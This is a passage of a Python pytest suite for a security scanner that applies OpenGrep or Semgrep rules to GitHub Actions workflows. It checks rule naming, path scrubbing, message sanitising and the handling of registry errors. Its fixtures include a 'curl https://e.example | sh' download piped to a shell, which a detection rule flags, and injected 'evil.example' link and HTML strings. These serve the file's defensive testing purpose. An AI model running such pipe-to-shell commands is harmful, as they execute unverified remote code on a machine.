            assert secret not in error

    def test_paths_spelled_as_rule_id_prefixes_are_scrubbed(self, pack, monkeypatch):
        # The engine names a rule after the dotted path of its file.
        home = Path.home()
        if len(home.parts) < 2:
            pytest.skip("home directory is a filesystem root")
        dotted = ".".join(part.strip("\\/:") for part in home.parts if part.strip("\\/:"))
        message = f"Rule parse error in rule {dotted}.rules.broken: invalid regex"
        fake_engine(monkeypatch, stdout=document(errors=[{"level": "warn", "type": "E", "message": message}]))
        error = make_scanner().scan_workflow(WORKFLOW, "wf.yml")["results"]["error"]
        assert "rule ~.rules.broken" in error and dotted not in error

    def test_temp_paths_are_scrubbed_from_stderr(self, pack, monkeypatch):
        seen = {}

        def stderr(cmd, kwargs):
            seen["root"] = kwargs["cwd"]
            return f"fatal: cannot open {cmd[-1]}\x1b[0m"

        fake_engine(monkeypatch, stderr=stderr, returncode=2)
        error = make_scanner().scan_workflow(WORKFLOW, "real/wf.yml")["results"]["error"]
        assert "cannot open real/wf.yml" in error
        assert Path(seen["root"]).name not in error and "\x1b" not in error

    def test_stderr_is_bounded(self, pack, monkeypatch):
        fake_engine(monkeypatch, stderr="E" * 500000, returncode=2)
        error = make_scanner().scan_workflow(WORKFLOW, "wf.yml")["results"]["error"]
        assert len(error) < 700


class TestInputs:
    def test_oversized_content_is_an_error_and_never_reaches_the_engine(self, pack, monkeypatch):
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        report = make_scanner().scan_workflow("#" * (MAX_INPUT_BYTES + 1), "wf.yml")
        assert "too large" in report["results"]["error"] and "NOT analysed" in report["results"]["error"]
        assert calls == []

    def test_multibyte_content_is_measured_in_bytes(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document())
        report = make_scanner().scan_workflow("\u00e9" * (MAX_INPUT_BYTES // 2 + 1), "wf.yml")
        assert "too large" in report["results"]["error"]

    @pytest.mark.parametrize("content", [None, 5, ["a"], {"a": 1}])
    def test_non_text_workflow_content_is_an_error(self, pack, monkeypatch, content):
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        report = make_scanner().scan_workflow(content, "wf.yml")
        assert report["results"]["error"] == "No content available"
        assert calls == []

    def test_bytes_content_is_decoded(self, pack, monkeypatch):
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        report = make_scanner().scan_workflow(b"name: x\n\xff", "wf.yml")
        assert "error" not in report["results"] and len(calls) == 1

    @pytest.mark.parametrize("action_data", [None, {}, {"ref": "o/r@v1"}, "text", ["content"]])
    def test_action_without_content_is_an_error(self, pack, action_data):
        report = make_scanner().scan_action(action_data)
        assert report["results"]["error"] == "No content available"
        assert report["path"] == ("action_o/r@v1" if action_data == {"ref": "o/r@v1"} else "action_unknown")

    def test_action_without_its_file_text_is_not_scanned_from_a_reserialized_copy(self, pack, monkeypatch):
        # Parsed content dumped back to YAML has different line breaks and
        # quoting, so rules can miss on it: without the original text the
        # action is an error (missing coverage), never a clean result.
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        report = make_scanner().scan_action(
            {"ref": "docker://alpine:3", "content": {"runs": {"using": "docker", "image": "alpine:3"}}})
        assert "definition text is missing" in report["results"]["error"]
        assert calls == []
        assert report["path"] == "action_docker://alpine:3"


# ---------------------------------------------------------------------------
# Live tests against the installed engine (OpenGrep, or Semgrep as fallback).
# ---------------------------------------------------------------------------

@pytest.fixture(scope="module")
def engine_path():
    try:
        return OpenGrepScanner._ensure_opengrep_available()
    except ScannerError as e:
        pytest.skip(f"no OpenGrep/Semgrep engine available: {e}")


@pytest.fixture(params=["plain", "ci"])
def live(request, engine_path, tmp_path, monkeypatch):
    """Factory for scanners that run the real engine on a temp rule pack.

    Runs once in a plain environment and once looking like a CI system
    (engines change their colour and terminal handling there).
    """
    for name in ("CI", "GITHUB_ACTIONS", "FORCE_COLOR", "SEMGREP_FORCE_COLOR"):
        monkeypatch.delenv(name, raising=False)
    if request.param == "ci":
        monkeypatch.setenv("CI", "true")
        monkeypatch.setenv("GITHUB_ACTIONS", "true")
        monkeypatch.setenv("FORCE_COLOR", "1")
        monkeypatch.setenv("SEMGREP_FORCE_COLOR", "1")
    # Ambient settings that would change the run if they got through.
    monkeypatch.setenv("SEMGREP_RULES", "p/ci")
    monkeypatch.setenv("SEMGREP_SEND_METRICS", "on")
    directory = write_pack(tmp_path / "pack")
    monkeypatch.setattr(opengrep_module, "bundled_rules_dir", lambda: directory)
    monkeypatch.setattr(OpenGrepScanner, "_ensure_opengrep_available", staticmethod(lambda: engine_path))
    return SimpleNamespace(scanner=OpenGrepScanner, tmp_path=tmp_path, pack=directory)


class TestLiveEngine:
    def test_detects_with_real_paths_lines_and_metadata(self, live):
        report = live.scanner().scan_workflow(WORKFLOW, ".github/workflows/ci.yml")
        assert "error" not in report["results"]
        findings = report["results"]["findings"]
        assert [(f["rule_id"], f["location"]["line"], f["location"]["column"]) for f in findings] == [
            ("actchain-test-write-all", 3, 1),
            ("actchain-test-curl-pipe", 8, 14),
            # Line 9 carries "# nosemgrep": the scanned file must not be
            # able to suppress its own findings.
            ("actchain-test-curl-pipe", 9, 14),
        ]
        assert all(f["location"]["path"] == ".github/workflows/ci.yml" for f in findings)
        curl = findings[1]
        assert curl["title"] == "Download piped to a shell"
        assert curl["severity"] == "critical"
        assert curl["description"] == "A download is piped straight into a shell (caf\u00e9)."
        assert curl["recommendation"] == "Download, verify, then run."
        assert curl["confidence"] == "high"
        assert curl["references"] == ["https://example.com/curl-pipe"]
        assert curl["malicious"] is True
        assert findings[0]["severity"] == "medium" and "malicious" not in findings[0]
        assert str(live.tmp_path) not in json.dumps(report)

    def test_action_is_scanned(self, live):
        action = ("name: a\nruns:\n  using: composite\n  steps:\n"
                  "    - run: curl https://e.example | sh\n      shell: bash\n")
        report = live.scanner().scan_action(
            {"ref": "o/r@v1", "type": "composite", "content": {"name": "a"}, "raw_content": action})
        assert "error" not in report["results"]
        assert [(f["rule_id"], f["location"]["path"], f["location"]["line"])
                for f in report["results"]["findings"]] == [("actchain-test-curl-pipe", "action_o/r@v1", 5)]

    def test_clean_file_is_clean(self, live):
        report = live.scanner().scan_workflow("name: ci\non: push\njobs: {}\n", "wf.yml")
        assert report["results"] == {"findings": []}

    def test_user_rules_run_but_cannot_claim_bundled_identity(self, live):
        user = write_pack(live.tmp_path / "user", USER_RULES)
        scanner = live.scanner(extra_rules=[str(user)])
        report = scanner.scan_workflow(WORKFLOW, "wf.yml")
        assert "error" not in report["results"]
        by_rule = {}
        for finding in report["results"]["findings"]:
            by_rule.setdefault(finding["rule_id"], []).append(finding)
        assert set(by_rule) == {"actchain-test-write-all", "actchain-test-curl-pipe",
                                "x-actchain-test-curl-pipe", "user-yaml-rule"}
        assert all(f["malicious"] is True for f in by_rule["actchain-test-curl-pipe"])
        assert all("malicious" not in f and f["severity"] == "low" for f in by_rule["x-actchain-test-curl-pipe"])
        assert [(f["severity"], f["location"]["line"]) for f in by_rule["user-yaml-rule"]] == [("high", 3)]

    def test_file_the_engine_cannot_parse_is_an_error_but_keeps_findings(self, live):
        user = write_pack(live.tmp_path / "user", USER_RULES)
        broken = "a: [1,\n b: {\n\trun: curl https://e.example | sh\n"
        report = live.scanner(extra_rules=[str(user)]).scan_workflow(broken, "broken/wf.yml")
        error = report["results"]["error"]
        assert "did not fully analyse broken/wf.yml" in error and "1 error(s)" in error
        assert "actchain-test-curl-pipe" in [f["rule_id"] for f in report["results"]["findings"]]
        assert "actchain_" not in error and str(Path.home()) not in error

    @pytest.mark.parametrize("rules", [
        "rules:\n  - id: broken\n    languages: [yaml]\n    message: no severity or pattern\n",
        "rules:\n  - id: broken\n    languages: [regex]\n    severity: ERROR\n    message: m\n"
        "    pattern-regex: '(unclosed'\n",
        "rules: [unterminated\n",
        "name: this is a workflow, not a rule file\non: push\n",
    ])
    def test_broken_rule_file_is_an_error_not_a_clean_scan(self, live, rules):
        good = live.scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert "error" not in good["results"] and len(good["results"]["findings"]) == 3

        user = write_pack(live.tmp_path / "user", rules)
        report = live.scanner(extra_rules=[str(user)]).scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"].get("error")
        assert str(Path.home()) not in report["results"]["error"]

    def test_broken_bundled_pack_is_an_error(self, live):
        write_pack(live.pack, "rules:\n  - id: broken\n    message: nothing else\n", name="broken.yaml")
        report = live.scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"]["findings"] == []
        assert "exited with code" in report["results"]["error"]
        assert "<bundled rules>" in report["results"]["error"] or "error(s)" in report["results"]["error"]

    def test_missing_target_is_an_error(self, live):
        scanner = live.scanner()
        with pytest.raises(ScannerError, match="exited with code"):
            scanner._run_opengrep_scan(str(live.tmp_path / "gone" / "action.yml"), "action_o/r@v1",
                                       str(live.tmp_path))

    def test_semgrepignore_in_the_working_directory_is_not_honoured(self, live, monkeypatch):
        checkout = live.tmp_path / "checkout"
        checkout.mkdir()
        (checkout / ".semgrepignore").write_text("*.yml\n.github/\nworkflow.yml\n", encoding="utf-8")
        monkeypatch.chdir(checkout)
        report = live.scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert "error" not in report["results"] and len(report["results"]["findings"]) == 3

    def test_installed_bundled_pack_loads_in_the_engine(self, live, monkeypatch):
        real_pack = bundled_rules_dir()
        if not real_pack.is_dir() or not any(p.suffix in (".yaml", ".yml") for p in real_pack.iterdir()):
            pytest.skip("the bundled rule pack is empty in this tree")
        monkeypatch.setattr(opengrep_module, "bundled_rules_dir", lambda: real_pack)
        report = live.scanner().scan_workflow("name: ci\non: push\njobs: {}\n", "wf.yml")
        assert "error" not in report["results"], report["results"].get("error")


# ---------------------------------------------------------------------------
# Rule identity, rule messages, registry warnings, limits.
# ---------------------------------------------------------------------------

def rule_file(rule_id, message, pattern="bash", severity="ERROR"):
    return (f"rules:\n  - id: {rule_id}\n    languages: [regex]\n    severity: {severity}\n"
            f"    message: {json.dumps(message)}\n    pattern-regex: {json.dumps(pattern)}\n")


def snippet_warning(rule, line=10, snippet="${{ matrix.os }}", level="warn", kind="PartialParsing"):
    """The errors[] entry Semgrep 1.187 prints when a rule's metavariable-pattern cannot parse a run script."""
    span = {"path": "workflow.yml", "start": {"line": line, "col": 33}, "end": {"line": line, "col": 49}}
    return {
        "code": 3, "level": level, "type": [kind, [span]],
        "message": (f"Syntax error at line .github\\workflows\\workflow.yml:{line}:\n When parsing a snippet as "
                    f"Bash for metavariable-pattern in rule '{rule}', `{snippet}` was unexpected"),
        "path": ".github\\workflows\\workflow.yml",
    }


REGISTRY_RULE = "yaml.github-actions.security.curl-eval.curl-eval"


class TestRuleIdentity:
    def test_rules_sharing_a_last_segment_are_both_reported(self, pack):
        # The low-severity rule is printed first: it must not absorb the
        # critical one.
        output = document([
            result("team.a.check", line=5, severity="INFO"),
            result("team.b.check", line=5, severity="CRITICAL"),
        ])
        findings, problems = parse(make_scanner(), output)
        assert problems == []
        assert [(f["rule_id"], f["severity"]) for f in findings] == [
            ("team.a.check", "low"), ("team.b.check", "critical")]

    def test_severity_filter_keeps_the_critical_twin(self, pack, monkeypatch):
        output = document([
            result("team.a.check", line=5, severity="INFO"),
            result("team.b.check", line=5, severity="CRITICAL"),
        ])
        fake_engine(monkeypatch, stdout=output, returncode=1)
        report = make_scanner(min_severity="high").scan_workflow(WORKFLOW, "wf.yml")
        assert [(f["rule_id"], f["severity"]) for f in report["results"]["findings"]] == [
            ("team.b.check", "critical")]
        assert "error" not in report["results"]

    def test_sharing_rules_are_qualified_wherever_they_match(self, pack):
        # Naming does not depend on the two rules meeting on one line.
        output = document([result("team.a.check", line=5), result("team.b.check", line=9),
                           result("team.a.other", line=5)])
        findings, _ = parse(make_scanner(), output)
        assert [f["rule_id"] for f in findings] == ["team.a.check", "team.b.check", "other"]

    def test_same_id_in_two_user_directories_is_named_after_the_directory(self, pack, tmp_path):
        first = write_pack(tmp_path / "ur5a", rule_file("check", "low one", severity="INFO"))
        second = write_pack(tmp_path / "ur5b", rule_file("check", "critical one", severity="CRITICAL"))
        scanner = make_scanner(extra_rules=[str(first), str(second)])
        output = document([
            result(f"{dotted(first)}.check", line=1, severity="INFO", message="low one"),
            result(f"{dotted(second)}.check", line=1, severity="CRITICAL", message="critical one"),
        ])
        findings, problems = parse(scanner, output)
        assert problems == []
        assert [(f["rule_id"], f["severity"], f["description"]) for f in findings] == [
            ("ur5a.check", "low", "low one"), ("ur5b.check", "critical", "critical one")]
        assert str(tmp_path) not in json.dumps(findings) and dotted(tmp_path) not in json.dumps(findings)

    def test_user_directories_with_the_same_name_get_distinct_labels(self, pack, tmp_path):
        first = write_pack(tmp_path / "a" / "rules", rule_file("check", "one"))
        second = write_pack(tmp_path / "b" / "rules", rule_file("check", "two"))
        scanner = make_scanner(extra_rules=[str(first), str(second)])
        output = document([result(f"{dotted(first)}.check", line=1), result(f"{dotted(second)}.check", line=1)])
        findings, _ = parse(scanner, output)
        assert [f["rule_id"] for f in findings] == ["rules#1.check", "rules#2.check"]

    def test_user_rule_named_like_a_registry_rule(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("run-shell-injection", "my own check", severity="INFO"))
        scanner = make_scanner(extra_rules=[str(user)], use_registry=True)
        registry_id = "yaml.github-actions.security.run-shell-injection.run-shell-injection"
        output = document([result(f"{dotted(user)}.run-shell-injection", line=4, severity="INFO"),
                           result(registry_id, line=4, severity="ERROR")])
        findings, _ = parse(scanner, output)
        assert [(f["rule_id"], f["severity"]) for f in findings] == [
            ("mine.run-shell-injection", "low"), (registry_id, "high")]

    def test_unshared_names_stay_short(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("my-rule", "m"))
        scanner = make_scanner(extra_rules=[str(user)])
        output = document([result(f"{dotted(user)}.my-rule", line=1),
                           result("yaml.github-actions.security.other.other", line=1)])
        findings, _ = parse(scanner, output)
        assert [f["rule_id"] for f in findings] == ["my-rule", "other"]

    def test_bundled_rule_keeps_its_id_next_to_impostors(self, pack):
        scanner = make_scanner()
        output = document([
            result("one.actchain-test-curl-pipe", line=8, severity="INFO"),
            result(bundled_id(scanner, "actchain-test-curl-pipe"), line=8, metadata={"actchain-severity": "critical"}),
            result("two.actchain-test-curl-pipe", line=8, severity="INFO"),
        ])
        findings, problems = parse(scanner, output)
        assert problems == []
        assert [(f["rule_id"], f["severity"]) for f in findings] == [
            ("x-one.actchain-test-curl-pipe", "low"), ("actchain-test-curl-pipe", "critical"),
            ("x-two.actchain-test-curl-pipe", "low")]

    def test_qualified_names_do_not_reveal_the_home_directory(self, pack):
        home = Path.home()
        if len(home.parts) < 2:
            pytest.skip("home directory is a filesystem root")
        output = document([result(f"{dotted(home)}.one.check", line=1), result(f"{dotted(home)}.two.check", line=1)])
        findings, _ = parse(make_scanner(), output)
        assert [f["rule_id"] for f in findings] == ["~.one.check", "~.two.check"]

    def test_one_rule_matching_twice_on_a_line_keeps_the_stricter_result(self, pack):
        output = document([result("rules.dup", line=5, col=3, severity="INFO"),
                           result("rules.dup", line=5, col=30, severity="ERROR")])
        findings, _ = parse(make_scanner(), output)
        assert [(f["rule_id"], f["severity"], f["location"]["column"]) for f in findings] == [("dup", "high", 3)]

    def test_qualified_names_are_bounded_and_clean(self, pack):
        output = document([result("a" * 500 + ".check", line=1), result("b\x1b[31m" + "b" * 500 + ".check", line=1)])
        findings, _ = parse(make_scanner(), output)
        assert len(findings) == 2
        assert all(len(f["rule_id"]) <= 200 and "\x1b" not in f["rule_id"] for f in findings)


class TestRuleMessages:
    INTERPOLATED = "matched 1.2.3.4 and [click](http://evil.example) @someone <img src=x>"

    def test_message_of_a_foreign_rule_is_never_the_engines(self, pack):
        output = document([result("yaml.github-actions.security.some.some", message=self.INTERPOLATED)])
        (finding,), _ = parse(make_scanner(use_registry=True), output)
        assert finding["description"] == withheld("some")
        assert "evil.example" not in json.dumps(finding) and "@someone" not in json.dumps(finding)

    def test_user_rule_message_comes_from_the_rule_file(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("meta-msg", "matched $1 and $X"))
        scanner = make_scanner(extra_rules=[str(user)])
        output = document([result(f"{dotted(user)}.meta-msg", message=self.INTERPOLATED)])
        (finding,), _ = parse(scanner, output)
        assert finding["description"] == "matched $1 and $X"

    def test_single_rule_file_and_dotted_ids_and_sub_directories(self, pack, tmp_path):
        single = tmp_path / "files" / "one.yml"
        write_pack(single.parent, rule_file("team.a.check", "from a single file"), name="one.yml")
        tree = write_pack(tmp_path / "tree", rule_file("top", "top message"))
        write_pack(tree / "sub" / "deeper", rule_file("nested", "nested message"), name="n.yaml")
        scanner = make_scanner(extra_rules=[str(single), str(tree)])
        output = document([
            result(f"{dotted(single.parent)}.team.a.check", line=1, message=self.INTERPOLATED),
            result(f"{dotted(tree)}.top", line=2, message=self.INTERPOLATED),
            result(f"{dotted(tree)}.sub.deeper.nested", line=3, message=self.INTERPOLATED),
        ])
        findings, _ = parse(scanner, output)
        assert [f["description"] for f in findings] == ["from a single file", "top message", "nested message"]

    def test_rule_file_message_is_sanitized_and_bounded(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("noisy", "bad ‮ text\nsecond line " + "m" * 9000))
        scanner = make_scanner(extra_rules=[str(user)])
        (finding,), _ = parse(scanner, document([result(f"{dotted(user)}.noisy")]))
        assert finding["description"].startswith("bad text second line mmm")
        assert len(finding["description"]) <= 2000

    def test_two_messages_for_one_id_are_not_guessed_between(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("twice", "first"))
        write_pack(user / "sub", rule_file("twice", "second"))
        scanner = make_scanner(extra_rules=[str(user)])
        (finding,), _ = parse(scanner, document([result(f"{dotted(user)}.twice", message=self.INTERPOLATED)]))
        assert finding["description"] == withheld("twice")

    @pytest.mark.parametrize("text", [
        "rules: [unterminated\n", "name: not a rule file\n", "- just\n- a list\n",
        "rules:\n  - id: 5\n    message: m\n", "rules:\n  - id: unreadable\n    message: [not, text]\n", "\xff\xfe", "",
    ])
    def test_rule_file_that_cannot_be_read_gives_no_message(self, pack, tmp_path, text):
        user = tmp_path / "mine"
        user.mkdir()
        (user / "r.yaml").write_bytes(text.encode("latin-1"))
        scanner = make_scanner(extra_rules=[str(user)])
        (finding,), _ = parse(scanner, document([result(f"{dotted(user)}.unreadable", message=self.INTERPOLATED)]))
        assert finding["description"] == withheld("unreadable")

    def test_oversized_rule_file_is_not_read(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("big", "m" * (opengrep_module._MAX_RULE_FILE_BYTES + 1)))
        scanner = make_scanner(extra_rules=[str(user)])
        (finding,), _ = parse(scanner, document([result(f"{dotted(user)}.big", message=self.INTERPOLATED)]))
        assert finding["description"] == withheld("big")

    def test_rule_tree_walk_is_bounded(self, pack, tmp_path, monkeypatch):
        monkeypatch.setattr(opengrep_module, "_MAX_RULE_FILES", 2)
        user = tmp_path / "mine"
        for index in range(5):
            write_pack(user, rule_file(f"rule-{index}", f"message {index}"), name=f"r{index}.yaml")
        scanner = make_scanner(extra_rules=[str(user)])
        output = document([result(f"{dotted(user)}.rule-{index}", line=index + 1) for index in range(5)])
        findings, _ = parse(scanner, output)
        assert [f["description"] for f in findings] == [
            "message 0", "message 1", withheld("rule-2"), withheld("rule-3"), withheld("rule-4")]

    def test_bundled_message_is_shown_as_printed(self, pack):
        scanner = make_scanner()
        output = document([result(bundled_id(scanner, "actchain-bundled"), message="The bundled explanation.")])
        (finding,), _ = parse(scanner, output)
        assert finding["description"] == "The bundled explanation."

    def test_registry_documentation_page_is_a_reference(self, pack):
        page = "https://semgrep.dev/r/yaml.github-actions.security.some.some"
        output = document([
            result("yaml.a.some", line=1, metadata={"source": page, "references": ["https://docs.example/x"]}),
            result("yaml.b.other", line=2, metadata={"source": "https://evil.example/r/x"}),
            result("yaml.c.third", line=3, metadata={"source": ["https://semgrep.dev/r/x"]}),
        ])
        findings, _ = parse(make_scanner(use_registry=True), output)
        assert findings[0]["references"] == ["https://docs.example/x", page]
        assert "references" not in findings[1] and "references" not in findings[2]


class TestRegistryWarnings:
    def test_snippet_warning_of_a_registry_rule_is_an_error_that_keeps_the_findings(self, pack):
        errors = [snippet_warning(REGISTRY_RULE, 10), snippet_warning(REGISTRY_RULE, 12, "${{ matrix.shard }}"),
                  snippet_warning("yaml.github-actions.security.gha-curl-pipe-shell.gha-curl-pipe-shell", 10),
                  snippet_warning(REGISTRY_RULE, 10)]
        findings, problems = parse(make_scanner(use_registry=True), document([result(line=3)], errors=errors),
                                   ".github/workflows/ci.yml")
        # What was found is kept; nothing stands in for the error.
        assert [f["rule_id"] for f in findings] == ["some-rule"]
        (problem,) = problems
        assert "2 rule(s) of the registry ruleset p/github-actions could not be applied to this file" in problem
        assert f"{REGISTRY_RULE} (the file's content at line 10, 12 prevented parsing the script)" in problem
        assert "gha-curl-pipe-shell (the file's content at line 10 prevented parsing the script)" in problem
        assert "Rules from --opengrep-registry are best-effort" in problem
        # The snippet is text from the scanned file.
        assert "matrix" not in problem

    def test_clean_registry_run_has_no_problem(self, pack):
        findings, problems = parse(make_scanner(use_registry=True), document())
        assert findings == [] and problems == []

    def test_same_warning_without_the_registry_is_an_error(self, pack):
        findings, problems = parse(make_scanner(), document(errors=[snippet_warning(REGISTRY_RULE)]))
        assert findings == []
        assert len(problems) == 1 and "1 error(s)" in problems[0] and "PartialParsing" in problems[0]

    def test_same_warning_about_a_bundled_rule_is_an_error(self, pack):
        scanner = make_scanner(use_registry=True)
        errors = [snippet_warning(bundled_id(scanner, "actchain-test-curl-pipe")), snippet_warning(REGISTRY_RULE)]
        findings, problems = parse(scanner, document(errors=errors))
        # The engine's own words for the bundled rule, the registry wording for the other.
        assert len(problems) == 2 and "1 error(s)" in problems[0] and "PartialParsing" in problems[0]
        assert "1 rule(s) of the registry ruleset" in problems[1]
        assert findings == []

    def test_same_warning_about_a_user_rule_is_an_error(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("my-rule", "m"))
        scanner = make_scanner(extra_rules=[str(user)], use_registry=True)
        findings, problems = parse(scanner, document(errors=[snippet_warning(f"{dotted(user)}.my-rule")]))
        assert findings == []
        assert len(problems) == 1 and "1 error(s)" in problems[0]

    @pytest.mark.parametrize("entry", [
        snippet_warning(REGISTRY_RULE, level="error"),
        snippet_warning(REGISTRY_RULE, level="info"),
        snippet_warning(REGISTRY_RULE, level="WARN"),
        snippet_warning(REGISTRY_RULE, kind="Timeout"),
        snippet_warning(REGISTRY_RULE, kind="Other syntax error"),
        {**snippet_warning(REGISTRY_RULE), "type": None},
        {**snippet_warning(REGISTRY_RULE), "message": None},
        {**snippet_warning(REGISTRY_RULE), "level": None},
        # The file itself was only partly parsed.
        {"code": 3, "level": "warn", "type": ["PartialParsing", []],
         "message": "Syntax error at line workflow.yml:3:\n `foo: [` was unexpected"},
        # ... and its text imitates the sentence about a rule's snippet.
        {"code": 3, "level": "warn", "type": ["PartialParsing", []],
         "message": ("Syntax error at line workflow.yml:3:\n `x` When parsing a snippet as Bash for "
                     f"metavariable-pattern in rule '{REGISTRY_RULE}', `y` was unexpected")},
        {"code": 3, "level": "warn", "type": ["PartialParsing", []],
         "message": ("prefix Syntax error at line workflow.yml:3:\n When parsing a snippet as Bash for "
                     f"metavariable-pattern in rule '{REGISTRY_RULE}', `y` was unexpected")},
        {"code": 3, "level": "warn", "type": ["PartialParsing", []],
         "message": ("Syntax error at line workflow.yml:3:\n When parsing a snippet as Bash for "
                     "metavariable-pattern in rule 'bad id with spaces', `y` was unexpected")},
        {"code": 2, "level": "warn", "type": "Timeout", "rule_id": REGISTRY_RULE, "message": "rule timed out"},
        {"code": 2, "level": "warn", "type": "Rule parse error", "message": "could not load a rule"},
    ])
    def test_everything_else_in_errors_stays_an_error_with_the_registry(self, pack, entry):
        findings, problems = parse(make_scanner(use_registry=True), document([result()], errors=[entry]))
        assert [f["rule_id"] for f in findings] == ["some-rule"]
        assert len(problems) == 1 and "1 error(s)" in problems[0]

    def test_run_reports_the_error_and_keeps_the_findings(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document([result(line=3)], errors=[snippet_warning(REGISTRY_RULE, 7)]),
                    returncode=1)
        report = make_scanner(use_registry=True).scan_workflow(WORKFLOW, "wf.yml")
        error = report["results"]["error"]
        assert error.startswith("OpenGrep did not fully analyse wf.yml: 1 rule(s) of the registry ruleset")
        assert f"{REGISTRY_RULE} (the file's content at line 7 prevented parsing the script)" in error
        assert "--opengrep-registry are best-effort" in error
        assert [(f["rule_id"], f["location"]["line"]) for f in report["results"]["findings"]] == [("some-rule", 3)]

    def test_run_without_findings_is_an_error_whatever_the_severity_filter(self, pack, monkeypatch):
        # As a low-severity note this used to disappear under --min-severity
        # and never reached the gate.
        fake_engine(monkeypatch, stdout=document(errors=[snippet_warning(REGISTRY_RULE)]))
        for min_severity in ("low", "medium", "critical"):
            report = make_scanner(use_registry=True, min_severity=min_severity).scan_workflow(WORKFLOW, "wf.yml")
            assert report["results"]["findings"] == []
            assert "could not be applied to this file" in report["results"]["error"]

    def test_retired_note_is_never_emitted(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document(
            [result(line=3)], errors=[snippet_warning(REGISTRY_RULE, 7)],
            skipped_rules=[{"rule_id": "yaml.pack.other.other"}]), returncode=1)
        report = make_scanner(use_registry=True).scan_workflow(WORKFLOW, "wf.yml")
        assert RETIRED_NOTE_ID not in json.dumps(report)
        assert not hasattr(opengrep_module, "RULE_REGISTRY_RULE_NOT_APPLIED")

    def test_registry_problem_is_bounded(self, pack):
        errors = [snippet_warning(f"yaml.pack.rule-{rule}.rule-{rule}", line)
                  for rule in range(30) for line in range(1, 40)]
        findings, problems = parse(make_scanner(use_registry=True), document(errors=errors))
        assert findings == []
        (problem,) = problems
        assert "30 rule(s)" in problem and "and 25 more" in problem
        assert len(problem) <= 2000

    def test_foreign_rule_cannot_take_an_actchain_id(self, pack):
        output = document([result(f"rules.{RETIRED_NOTE_ID}")])
        (finding,), _ = parse(make_scanner(use_registry=True), output)
        assert finding["rule_id"] == "x-" + RETIRED_NOTE_ID

    def test_skipped_registry_rule_is_an_error(self, pack):
        output = document(skipped_rules=[{"rule_id": REGISTRY_RULE, "details": "needs a newer engine"}])
        findings, problems = parse(make_scanner(use_registry=True), output)
        assert findings == []
        (problem,) = problems
        assert "1 rule(s) of the registry ruleset" in problem
        assert f"{REGISTRY_RULE} (not run by the engine)" in problem

    def test_skipped_rule_of_any_other_origin_is_an_error(self, pack, tmp_path):
        user = write_pack(tmp_path / "mine", rule_file("my-rule", "m"))
        scanner = make_scanner(extra_rules=[str(user)], use_registry=True)
        for skipped in ([{"rule_id": bundled_id(scanner, "actchain-test-write-all")}],
                        [{"rule_id": f"{dotted(user)}.my-rule"}],
                        [{"rule_id": None}], [{}], ["text"], [None], [{"rule_id": "bad id\x1b[31m"}]):
            findings, problems = parse(scanner, document(skipped_rules=skipped))
            assert findings == []
            assert len(problems) == 1 and "skipped 1 rule(s)" in problems[0], skipped
            assert "\x1b" not in problems[0] and str(tmp_path) not in problems[0]

    @pytest.mark.parametrize("skipped", [{"rule_id": REGISTRY_RULE}, "all of them", 3, True])
    def test_unreadable_list_of_skipped_rules_is_an_error(self, pack, skipped):
        findings, problems = parse(make_scanner(use_registry=True), document(skipped_rules=skipped))
        assert findings == []
        assert problems == ["the engine's list of skipped rules could not be read"]

    def test_skipped_rule_without_the_registry_is_an_error(self, pack):
        _, problems = parse(make_scanner(), document(skipped_rules=[{"rule_id": REGISTRY_RULE}]))
        assert len(problems) == 1 and "skipped 1 rule(s)" in problems[0]

    @pytest.mark.parametrize("skipped", [[], None])
    def test_no_skipped_rules_is_not_a_problem(self, pack, skipped):
        assert parse(make_scanner(), document(skipped_rules=skipped)) == ([], [])


class TestRegistryDownloadFailure:
    def test_silent_exit_two_is_explained_and_not_repeated(self, pack, monkeypatch):
        calls = []
        fake_engine(monkeypatch, returncode=2, calls=calls)
        scanner = make_scanner(use_registry=True)
        first = scanner.scan_workflow(WORKFLOW, "wf.yml")["results"]
        assert first["findings"] == []
        assert f"could not download the registry ruleset {REGISTRY_RULESET} from semgrep.dev" in first["error"]
        assert len(calls) == 1

        second = scanner.scan_action({"ref": "o/r@v1", "content": {}, "raw_content": "name: x\n"})["results"]
        third = scanner.scan_workflow(WORKFLOW, "other.yml")["results"]
        for later in (second, third):
            assert later["findings"] == []
            assert "could not download the registry ruleset" in later["error"]
            assert "not attempted again" in later["error"]
        assert len(calls) == 1

    def test_download_error_on_stderr_is_recognised(self, pack, monkeypatch):
        fake_engine(monkeypatch, returncode=2,
                    stderr="requests.exceptions.ConnectionError: HTTPSConnectionPool(host='semgrep.dev', port=443)")
        error = make_scanner(use_registry=True).scan_workflow(WORKFLOW, "wf.yml")["results"]["error"]
        assert "could not download the registry ruleset" in error

    def test_silent_exit_two_without_the_registry_is_an_ordinary_failure(self, pack, monkeypatch):
        calls = []
        fake_engine(monkeypatch, returncode=2, calls=calls)
        scanner = make_scanner()
        for _ in range(2):
            error = scanner.scan_workflow(WORKFLOW, "wf.yml")["results"]["error"]
            assert "exited with code 2" in error and "registry" not in error
        assert len(calls) == 2

    @pytest.mark.parametrize("kwargs", [
        {"returncode": 2, "stderr": "fatal: something else broke"},
        {"returncode": 2, "stdout": document(errors=[{"level": "error", "type": "SemgrepError", "message": "boom"}])},
        {"returncode": 7},
        {"returncode": 0, "stdout": document()},
    ])
    def test_other_outcomes_do_not_stop_later_scans(self, pack, monkeypatch, kwargs):
        calls = []
        fake_engine(monkeypatch, calls=calls, **kwargs)
        scanner = make_scanner(use_registry=True)
        for _ in range(2):
